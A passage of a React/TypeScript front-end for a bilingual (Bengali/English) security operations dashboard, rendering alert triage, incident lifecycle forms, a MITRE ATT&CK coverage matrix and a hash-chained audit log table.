                  {/* Transition Form */}
                  <div className="space-y-2.5">
                    <div className="text-xs font-semibold text-[var(--text-primary)]">
                      {bn ? 'অ্যালার্টের অবস্থা পরিবর্তন করুন' : 'Transition Alert State'}
                    </div>
                    {ALLOWED_ALERT_TRANSITIONS[selectedAlert.status].length === 0 ? (
                      <div className="text-xs text-[var(--text-secondary)] font-mono">
                        Terminal state ({selectedAlert.status}) — no further non-admin transitions.
                      </div>
                    ) : (
                      <>
                        <select
                          value={alertNextStatus}
                          onChange={(e) => setAlertNextStatus(e.target.value as AlertStatus)}
                          className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono"
                        >
                          {ALLOWED_ALERT_TRANSITIONS[selectedAlert.status].map((st) => (
                            <option key={st} value={st}>
                              {selectedAlert.status} → {st}
                            </option>
                          ))}
                        </select>
                        <textarea
                          rows={2}
                          value={alertTriageNotes}
                          onChange={(e) => setAlertTriageNotes(e.target.value)}
                          placeholder={bn ? 'ট্রায়াজ নোট লিখুন...' : 'Document analyst triage notes...'}
                          className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] p-2.5 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-muted)]"
                        />
                        <button
                          type="button"
                          disabled={busy}
                          onClick={() => void handleSubmitAlertTransition()}
                          className="rounded bg-[var(--accent-primary)] px-3.5 py-1.5 text-xs font-semibold text-[var(--accent-primary-fg)] hover:bg-[var(--accent-primary-hover)] cursor-pointer disabled:opacity-50"
                        >
                          {bn ? 'অবস্থা সংরক্ষণ ও অডিট করুন' : 'Save Triage Transition'}
                        </button>
                      </>
                    )}
                  </div>

                  {/* Promote to Incident */}
                  <div className="space-y-2.5 md:border-l md:border-[var(--border-subtle)] md:pl-4">
                    <div className="text-xs font-semibold text-[var(--accent-primary)]">
                      {bn ? 'ইনসিডেন্টে উন্নীত করুন (এক-ক্লিক)' : 'Promote Alert to Security Incident'}
                    </div>
                    {selectedAlert.incidentId ? (
                      <div className="rounded border border-[var(--status-info-border)] bg-[var(--status-info-bg)] p-3 text-xs font-mono text-[var(--status-info)]">
                        Already linked to Incident: {selectedAlert.incidentId}
                      </div>
                    ) : (
                      <>
                        <p className="text-[11px] text-[var(--text-secondary)]">
                          {bn
                            ? 'একটি নতুন SecurityIncident তৈরি করবে, এই অ্যালার্টকে ESCALATED অবস্থায় লিংক করবে এবং WORM অডিট লগ করবে।'
                            : 'Creates a linked SecurityIncident with triggering event evidence, escalates this alert, and records WORM audit provenance.'}
                        </p>
                        <div className="flex items-center gap-2">
                          <select
                            value={promotePriority}
                            onChange={(e) => setPromotePriority(e.target.value as IncidentPriority)}
                            className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-1.5 text-xs text-[var(--text-primary)] font-mono"
                          >
                            {INCIDENT_PRIORITY_VALUES.map((p) => (
                              <option key={p} value={p}>
                                Priority {p}
                              </option>
                            ))}
                          </select>
                          <button
                            type="button"
                            disabled={busy}
                            onClick={() => void handlePromoteAlert()}
                            className="inline-flex items-center gap-1.5 rounded bg-[var(--accent-primary)] px-3.5 py-1.5 text-xs font-semibold text-[var(--accent-primary-fg)] hover:bg-[var(--accent-primary-hover)] cursor-pointer disabled:opacity-50"
                          >
                            <ArrowUpRight className="h-3.5 w-3.5" />
                            {bn ? 'ইনসিডেন্ট তৈরি করুন' : 'Promote to Incident'}
                          </button>
                        </div>
                      </>
                    )}
                  </div>
                </div>
              </div>
            )}
          </ModalDialog>

          {filteredAlerts.length === 0 ? (
            <div className="rounded-lg border border-dashed border-[var(--border-strong)] bg-[var(--surface)] p-8 text-center text-xs text-[var(--text-secondary)]">
              {bn
                ? 'কোনো সংরক্ষিত অ্যালার্ট নেই। ট্যাব ২-এ একটি টেলিমেট্রি ব্যাচ ইনজেস্ট করলে কোরিলেশন ইঞ্জিন স্বয়ংক্রিয়ভাবে অ্যালার্ট তৈরি করবে।'
                : 'No persisted alerts yet. Ingest a telemetry batch in Tab 2 to trigger deterministic baseline correlation alerts.'}
            </div>
          ) : (
            <div className="space-y-2.5">
              {filteredAlerts.map((al) => (
                <div
                  key={al.id}
                  className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-4 flex flex-col md:flex-row md:items-center justify-between gap-3"
                >
                  <div className="space-y-1">
                    <div className="flex items-center gap-2 flex-wrap">
                      <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-bold ${SEVERITY_BADGE[al.severity]}`}>
                        {al.severity}
                      </span>
                      <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono ${ALERT_STATUS_BADGE[al.status]}`}>
                        {al.status}
                      </span>
                      <span className="text-[11px] font-mono text-[var(--accent-primary)]">{al.ruleId}</span>
                      <span className="text-[11px] font-mono text-[var(--status-danger)]">{al.mitreTechnique}</span>
                      <span className="text-[10px] font-mono text-[var(--text-muted)]">
                        conf:{al.confidence}% · {al.provenance}
                      </span>
                    </div>
                    <div className="text-sm font-semibold text-[var(--text-primary)]">
                      {bn ? al.titleBn : al.titleEn}
                    </div>
                    <div className="text-[11px] font-mono text-[var(--text-secondary)]">
                      Target: {al.targetAsset} · Events: {al.eventIds.length}
                      {al.incidentId ? ` · Linked Incident: ${al.incidentId}` : ''}
                    </div>
                    {al.triageNotes && (
                      <div className="text-xs text-[var(--text-secondary)] italic">Note: {al.triageNotes}</div>
                    )}
                  </div>

                  <button
                    type="button"
                    onClick={() => handleOpenAlertTriage(al)}
                    className="rounded border border-[var(--accent-primary)]/40 bg-[var(--accent-subtle)] px-3 py-1.5 text-xs font-semibold text-[var(--accent-primary)] hover:opacity-90 cursor-pointer shrink-0"
                  >
                    {bn ? 'ট্রায়াজ / প্রমোশন' : 'Triage / Promote'}
                  </button>
                </div>
              ))}
            </div>
          )}
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 4: INCIDENT LIFECYCLE MANAGER                                     */}
      {/* ===================================================================== */}
      {subTab === 'incidents' && (
        <div className="space-y-4">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
            <div>
              <h3 className="text-sm font-bold text-[var(--text-primary)]">
                {bn ? 'ইনসিডেন্ট লাইফসাইকেল ম্যানেজার' : 'Incident Lifecycle Manager'}
              </h3>
              <p className="text-xs text-[var(--text-secondary)]">
                NEW → TRIAGING → CONTAINMENT → ERADICATION → RECOVERY → POST_INCIDENT_REVIEW → CLOSED
              </p>
            </div>
            <button
              type="button"
              onClick={() => setShowIncidentForm((p) => !p)}
              className="inline-flex items-center gap-1.5 rounded-md bg-[var(--accent-primary)] px-3.5 py-2 text-xs font-semibold text-[var(--accent-primary-fg)] hover:bg-[var(--accent-primary-hover)] cursor-pointer shrink-0"
            >
              <Plus className="h-3.5 w-3.5" />
              {bn ? 'নতুন ইনসিডেন্ট খুলুন' : 'Open Standalone Incident'}
            </button>
          </div>

          {showIncidentForm && (
            <form
              onSubmit={(e) => void handleCreateIncident(e)}
              className="rounded-lg border border-[var(--border-strong)] bg-[var(--surface)] p-4 grid grid-cols-1 md:grid-cols-2 gap-3"
            >
              <div>
                <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Title (English)</label>
                <input
                  type="text"
                  required
                  minLength={3}
                  value={incTitleEn}
                  onChange={(e) => setIncTitleEn(e.target.value)}
                  placeholder="e.g., Suspected Webroot Tampering on Ministry Portal"
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-muted)]"
                />
              </div>
              <div>
                <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">শিরোনাম (বাংলা)</label>
                <input
                  type="text"
                  value={incTitleBn}
                  onChange={(e) => setIncTitleBn(e.target.value)}
                  placeholder="মন্ত্রণালয় পোর্টালে সন্দেহজনক ওয়েবরুট পরিবর্তন"
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-muted)]"
                />
              </div>
              <div className="grid grid-cols-3 gap-2">
                <div>
                  <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Severity</label>
                  <select
                    value={incSeverity}
                    onChange={(e) => setIncSeverity(e.target.value as SiemSeverity)}
                    className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2 py-2 text-xs text-[var(--text-primary)] font-mono"
                  >
                    {SIEM_SEVERITY_VALUES.map((s) => (
                      <option key={s} value={s}>
                        {s}
                      </option>
                    ))}
                  </select>
                </div>
                <div>
                  <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Priority</label>
                  <select
                    value={incPriority}
                    onChange={(e) => setIncPriority(e.target.value as IncidentPriority)}
                    className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2 py-2 text-xs text-[var(--text-primary)] font-mono"
                  >
                    {INCIDENT_PRIORITY_VALUES.map((p) => (
                      <option key={p} value={p}>
                        {p}
                      </option>
                    ))}
                  </select>
                </div>
                <div>
                  <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Provenance</label>
                  <select
                    value={incProvenance}
                    onChange={(e) => setIncProvenance(e.target.value as SiemProvenance)}
                    className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2 py-2 text-xs text-[var(--text-primary)] font-mono"
                  >
                    {SIEM_PROVENANCE_VALUES.map((p) => (
                      <option key={p} value={p}>
                        {p}
                      </option>
                    ))}
                  </select>
                </div>
              </div>
              <div>
                <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">
                  Related Assets (comma-separated)
                </label>
                <input
                  type="text"
                  value={incAssetsInput}
                  onChange={(e) => setIncAssetsInput(e.target.value)}
                  placeholder="bangladesh.gov.bd, gw-cbs-prd-01"
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono placeholder:text-[var(--text-muted)]"
                />
              </div>
              <div>
                <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">
                  Initial Evidence Refs (comma-separated)
                </label>
                <input
                  type="text"
                  value={incEvidenceInput}
                  onChange={(e) => setIncEvidenceInput(e.target.value)}
                  placeholder="evt_abc123, ticket-CIRT-2026-01"
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono placeholder:text-[var(--text-muted)]"
                />
              </div>
              <div>
                <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Analyst Notes</label>
                <input
                  type="text"
                  value={incNotesInput}
                  onChange={(e) => setIncNotesInput(e.target.value)}
                  placeholder="Initial triage findings..."
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-muted)]"
                />
              </div>
              <div className="md:col-span-2 flex justify-end gap-2 pt-2 border-t border-[var(--border-subtle)]">
                <button
                  type="button"
                  onClick={() => setShowIncidentForm(false)}
                  className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-1.5 text-xs text-[var(--text-secondary)] hover:text-[var(--text-primary)] cursor-pointer"
                >
                  {bn ? 'বাতিল' : 'Cancel'}
                </button>
                <button
                  type="submit"
                  disabled={busy}
                  className="rounded bg-[var(--accent-primary)] px-4 py-1.5 text-xs font-semibold text-[var(--accent-primary-fg)] hover:bg-[var(--accent-primary-hover)] cursor-pointer disabled:opacity-50"
                >
                  {bn ? 'ইনসিডেন্ট সংরক্ষণ করুন' : 'Create Incident'}
                </button>
              </div>
            </form>
          )}

          <ModalDialog
            open={Boolean(selectedIncident)}
            onClose={() => setSelectedIncident(null)}
            title={
              selectedIncident
                ? bn && selectedIncident.titleBn
                  ? selectedIncident.titleBn
                  : selectedIncident.titleEn
                : ''
            }
            subtitle={
              selectedIncident
                ? `${selectedIncident.id} · Current: ${selectedIncident.status}`
                : undefined
            }
            closeLabel={bn ? 'বাতিল' : 'Cancel'}
            maxWidthClass="max-w-3xl"
          >
            {selectedIncident && (
              <div className="space-y-3">
                <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
                  <div>
                    <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Next Lifecycle Stage</label>
                    <select
                      value={incEditStatus}
                      onChange={(e) => setIncEditStatus(e.target.value as IncidentStatus)}
                      className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2.5 py-2 text-xs text-[var(--text-primary)] font-mono"
                    >
                      <option value={selectedIncident.status}>{selectedIncident.status} (Keep Stage)</option>
                      {ALLOWED_INCIDENT_TRANSITIONS[selectedIncident.status].map((st) => (
                        <option key={st} value={st}>
                          {selectedIncident.status} → {st}
                        </option>
                      ))}
                    </select>
                  </div>
                  <div>
                    <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Priority</label>
                    <select
                      value={incEditPriority}
                      onChange={(e) => setIncEditPriority(e.target.value as IncidentPriority)}
                      className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2.5 py-2 text-xs text-[var(--text-primary)] font-mono"
                    >
                      {INCIDENT_PRIORITY_VALUES.map((p) => (
                        <option key={p} value={p}>
                          {p}
                        </option>
                      ))}
                    </select>
                  </div>
                  <div>
                    <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Attach Evidence Ref</label>
                    <input
                      type="text"
                      value={incEditNewEvidence}
                      onChange={(e) => setIncEditNewEvidence(e.target.value)}
                      placeholder="e.g., sha256:9f82a... or pcap-01"
                      className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2.5 py-2 text-xs text-[var(--text-primary)] font-mono placeholder:text-[var(--text-muted)]"
                    />
                  </div>
                </div>

                <div>
                  <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">Analyst Investigation Notes</label>
                  <textarea
                    rows={2}
                    value={incEditNotes}
                    onChange={(e) => setIncEditNotes(e.target.value)}
                    className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] p-2.5 text-xs text-[var(--text-primary)]"
                  />
                </div>

                <div>
                  <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">
                    Post-Incident Closure Summary {incEditStatus === 'CLOSED' && <span className="text-[var(--status-warning)]">(REQUIRED ≥ 8 chars)</span>}
                  </label>
                  <textarea
                    rows={2}
                    value={incEditSummary}
                    onChange={(e) => setIncEditSummary(e.target.value)}
                    placeholder={bn ? 'রুট কজ, কনটেইনমেন্ট ও পুনরুদ্ধার সারাংশ লিখুন...' : 'Document root cause, containment, and recovery verification...'}
                    className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] p-2.5 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-muted)]"
                  />
                </div>

                <div className="flex justify-end gap-2 pt-2 border-t border-[var(--border-subtle)]">
                  <button
                    type="button"
                    onClick={() => setSelectedIncident(null)}
                    className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-1.5 text-xs text-[var(--text-secondary)] hover:text-[var(--text-primary)] cursor-pointer"
                  >
                    {bn ? 'বাতিল' : 'Cancel'}
                  </button>
                  <button
                    type="button"
                    disabled={busy}
                    onClick={() => void handleUpdateIncident()}
                    className="rounded bg-[var(--status-success)] px-4 py-1.5 text-xs font-semibold text-[var(--status-success-fg)] hover:opacity-90 cursor-pointer disabled:opacity-50"
                  >
                    {bn ? 'হালনাগাদ ও অডিট করুন' : 'Update Incident'}
                  </button>
                </div>
              </div>
            )}
          </ModalDialog>

          {incidents.length === 0 ? (
            <div className="rounded-lg border border-dashed border-[var(--border-strong)] bg-[var(--surface)] p-8 text-center text-xs text-[var(--text-secondary)]">
              {bn
                ? 'কোনো ইনসিডেন্ট নেই। অ্যালার্ট ওয়ার্কবেঞ্চ থেকে প্রমোট করুন অথবা নতুন ইনসিডেন্ট খুলুন।'
                : 'No incidents recorded yet. Promote an alert from the Alerts Workbench or open a standalone incident.'}
            </div>
          ) : (
            <div className="space-y-3">
              {incidents.map((inc) => (
                <div key={inc.id} className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-4 space-y-2.5">
                  <div className="flex flex-col md:flex-row md:items-start justify-between gap-3">
                    <div className="space-y-1">
                      <div className="flex items-center gap-2 flex-wrap">
                        <span className="rounded bg-[var(--surface-secondary)] border border-[var(--border-strong)] px-1.5 py-0.5 text-[10px] font-mono font-bold text-[var(--text-primary)]">
                          {inc.priority}
                        </span>
                        <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-bold ${SEVERITY_BADGE[inc.severity]}`}>
                          {inc.severity}
                        </span>
                        <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-semibold ${INCIDENT_STATUS_BADGE[inc.status]}`}>
                          {inc.status}
                        </span>
                        <span className="text-[10px] font-mono text-[var(--text-muted)]">{inc.id} · {inc.provenance}</span>
                      </div>
                      <div className="text-sm font-bold text-[var(--text-primary)]">
                        {bn && inc.titleBn ? inc.titleBn : inc.titleEn}
                      </div>
                    </div>

                    {inc.status !== 'CLOSED' ? (
                      <button
                        type="button"
                        onClick={() => handleOpenIncidentEditor(inc)}
                        className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-1.5 text-xs font-semibold text-[var(--accent-primary)] hover:border-[var(--accent-primary)] cursor-pointer shrink-0"
                      >
                        {bn ? 'লাইফসাইকেল আপডেট' : 'Advance Lifecycle'}
                      </button>
                    ) : (
                      <span className="inline-flex items-center gap-1 text-[11px] font-mono text-[var(--status-success)]">
                        <ShieldCheck className="h-3.5 w-3.5" />
                        CLOSED
                      </span>
                    )}
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-3 gap-2 text-[11px] font-mono">
                    <div className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2.5 py-1.5">
                      <span className="text-[var(--text-muted)]">Linked Alerts: </span>
                      <span className="text-[var(--text-primary)]">{inc.linkedAlertIds.length > 0 ? inc.linkedAlertIds.join(', ') : 'None'}</span>
                    </div>
                    <div className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2.5 py-1.5">
                      <span className="text-[var(--text-muted)]">Assets: </span>
                      <span className="text-[var(--text-primary)]">{inc.relatedAssets.length > 0 ? inc.relatedAssets.join(', ') : 'None'}</span>
                    </div>
                    <div className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2.5 py-1.5">
                      <span className="text-[var(--text-muted)]">Evidence Refs: </span>
                      <span className="text-[var(--text-primary)]">{inc.evidenceRefs.length}</span>
                    </div>
                  </div>

                  {inc.analystNotes && (
                    <div className="text-xs text-[var(--text-secondary)]">
                      <span className="font-mono text-[10px] text-[var(--text-muted)] uppercase mr-1.5">Notes:</span>
                      {inc.analystNotes}
                    </div>
                  )}

                  {inc.postIncidentSummary && (
                    <div className="rounded border border-[var(--status-success-border)] bg-[var(--status-success-bg)] px-3 py-2 text-xs text-[var(--status-success)]">
                      <span className="font-mono text-[10px] uppercase mr-1.5 font-bold">
                        Post-Incident Summary:
                      </span>
                      {inc.postIncidentSummary}
                    </div>
                  )}
                </div>
              ))}
            </div>
          )}
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 5: MITRE ATT&CK COVERAGE & TAMPER-EVIDENT WORM AUDIT TRAIL       */}
      {/* ===================================================================== */}
      {subTab === 'mitre' && (
        <div className="space-y-5">
          <div className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-4 space-y-4">
            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2">
              <div>
                <h3 className="text-sm font-bold text-[var(--text-primary)]">
                  {bn ? 'MITRE ATT&CK ট্যাকটিক ও টেকনিক কভারেজ ম্যাট্রিক্স' : 'MITRE ATT&CK Tactic & Technique Coverage Matrix'}
                </h3>
                <p className="text-xs text-[var(--text-secondary)]">
                  {bn
                    ? 'সক্রিয় রুল, কোরিলেটেড অ্যালার্ট এবং OCSF-1.1 ইভেন্ট থেকে রিয়েল-টাইম কভারেজ। প্রোভেন্যান্স: REAL'
                    : 'Live server-computed coverage across baseline detection rules, active alerts, and OCSF-1.1 telemetry events. Provenance: REAL'}
                </p>
              </div>
              {mitreCoverage && (
                <div className="flex items-center gap-2 text-[11px] font-mono">
                  <span className="rounded bg-[var(--status-success-bg)] border border-[var(--status-success-border)] px-2 py-1 text-[var(--status-success)]">
                    DETECTED: {mitreCoverage.summary.detectedTechniquesCount}/{mitreCoverage.summary.totalMappedTechniques}
                  </span>
                  <span className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2 py-1 text-[var(--text-secondary)]">
                    EVENTS MATCHED: {mitreCoverage.summary.totalEventsMatched}
                  </span>
                </div>
              )}
            </div>

            {!mitreCoverage || mitreCoverage.techniques.length === 0 ? (
              <div className="py-6 text-center text-xs text-[var(--text-muted)]">
                {bn ? 'MITRE ATT&CK ম্যাট্রিক্স ডেটা উপলব্ধ নয়।' : 'No MITRE ATT&CK technique telemetry loaded yet.'}
              </div>
            ) : (
              <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-3">
                {mitreCoverage.techniques.map((tech) => (
                  <div
                    key={tech.techniqueId}
                    className={`rounded-md border p-3.5 space-y-2 ${
                      tech.coverageStatus === 'DETECTED'
                        ? 'border-[var(--status-danger-border)] bg-[var(--status-danger-bg)]'
                        : 'border-[var(--border-subtle)] bg-[var(--surface-secondary)]'
                    }`}
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span className="text-xs font-mono font-bold text-[var(--accent-primary)]">{tech.techniqueId}</span>
                      <span
                        className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-semibold ${
                          tech.coverageStatus === 'DETECTED'
                            ? 'bg-[var(--status-danger-bg)] text-[var(--status-danger)] border-[var(--status-danger-border)]'
                            : 'bg-[var(--surface)] text-[var(--text-secondary)] border-[var(--border-subtle)]'
                        }`}
                      >
                        {tech.coverageStatus}
                      </span>
                    </div>
                    <div className="text-xs font-semibold text-[var(--text-primary)]">{tech.tactic}</div>
                    <div className="text-[11px] text-[var(--text-secondary)] line-clamp-2">
                      {tech.ruleTitles.join(' · ') || 'Observed in telemetry'}
                    </div>
                    <div className="flex items-center justify-between text-[10px] font-mono pt-1 border-t border-[var(--border-subtle)] text-[var(--text-secondary)]">
                      <span>Active Alerts: <strong className="text-[var(--status-danger)]">{tech.activeAlertCount}</strong></span>
                      <span>Events: <strong className="text-[var(--accent-primary)]">{tech.matchedEventCount}</strong></span>
                      <span className={`rounded border px-1 ${SEVERITY_BADGE[tech.maxSeverity]}`}>{tech.maxSeverity}</span>
                    </div>
                  </div>
                ))}
              </div>
            )}
          </div>

          {/* WORM Audit Chain Verification Ledger */}
          <div className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-4 space-y-3">
            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2">
              <div className="flex items-center gap-2">
                <FileCheck2 className="h-4 w-4 text-[var(--status-success)]" />
                <h3 className="text-sm font-bold text-[var(--text-primary)]">
                  {bn ? 'SOC অপরিবর্তনীয় WORM SHA-256 অডিট চেইন' : 'Immutable SOC WORM SHA-256 Audit Chain'}
                </h3>
              </div>
              {auditTrail && (
                <span
                  className={`rounded border px-2.5 py-1 text-[11px] font-mono font-semibold ${
                    auditTrail.chainVerification.status === 'VERIFIED'
                      ? 'bg-[var(--status-success-bg)] text-[var(--status-success)] border-[var(--status-success-border)]'
                      : 'bg-[var(--status-danger-bg)] text-[var(--status-danger)] border-[var(--status-danger-border)]'
                  }`}
                >
                  CHAIN: {auditTrail.chainVerification.status} ({auditTrail.chainVerification.checkedCount} entries)
                </span>
              )}
            </div>

            {!auditTrail || auditTrail.logs.length === 0 ? (
              <div className="py-6 text-center text-xs text-[var(--text-muted)]">
                {bn ? 'এই টেন্যান্টের জন্য এখনো কোনো SOC অডিট রেকর্ড তৈরি হয়নি।' : 'No SOC WORM audit entries recorded for this tenant yet.'}
              </div>
            ) : (
              <div className="overflow-x-auto">
                <table className="w-full text-left text-xs">
                  <thead className="border-b border-[var(--border-subtle)] text-[10px] font-mono uppercase text-[var(--text-secondary)]">
                    <tr>
                      <th scope="col" className="py-2 pr-3">Seq</th>
                      <th scope="col" className="py-2 pr-3">Action / Target</th>
                      <th scope="col" className="py-2 pr-3">Actor</th>
                      <th scope="col" className="py-2 pr-3">Summary</th>
                      <th scope="col" className="py-2">SHA-256 Chain</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-[var(--border-subtle)]">
                    {auditTrail.logs.slice(0, 25).map((entry) => (
                      <tr key={entry.id} className="hover:bg-[var(--surface-secondary)] align-top">
                        <td className="py-2 pr-3 font-mono text-[var(--accent-primary)]">#{entry.sequence}</td>
                        <td className="py-2 pr-3 font-mono">
                          <div className="text-[var(--text-primary)]">{entry.action}</div>
                          <div className="text-[10px] text-[var(--text-muted)]">{entry.targetType}:{entry.targetId}</div>
                        </td>
                        <td className="py-2 pr-3 font-mono text-[11px] text-[var(--text-secondary)]">
                          <div>{entry.actorUid}</div>
                          <div className="text-[10px] text-[var(--text-muted)]">{entry.actorRole}</div>
                        </td>
                        <td className="py-2 pr-3 text-[var(--text-primary)] max-w-md">{entry.summary}</td>
                        <td className="py-2 font-mono text-[10px] text-[var(--text-secondary)] whitespace-nowrap">
                          <div>hash:{entry.entryHash.slice(0, 12)}…</div>
                          <div className="text-[var(--text-muted)]">prev:{entry.prevHash.slice(0, 12)}…</div>
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        </div>
      )}
    </div>
  );
};
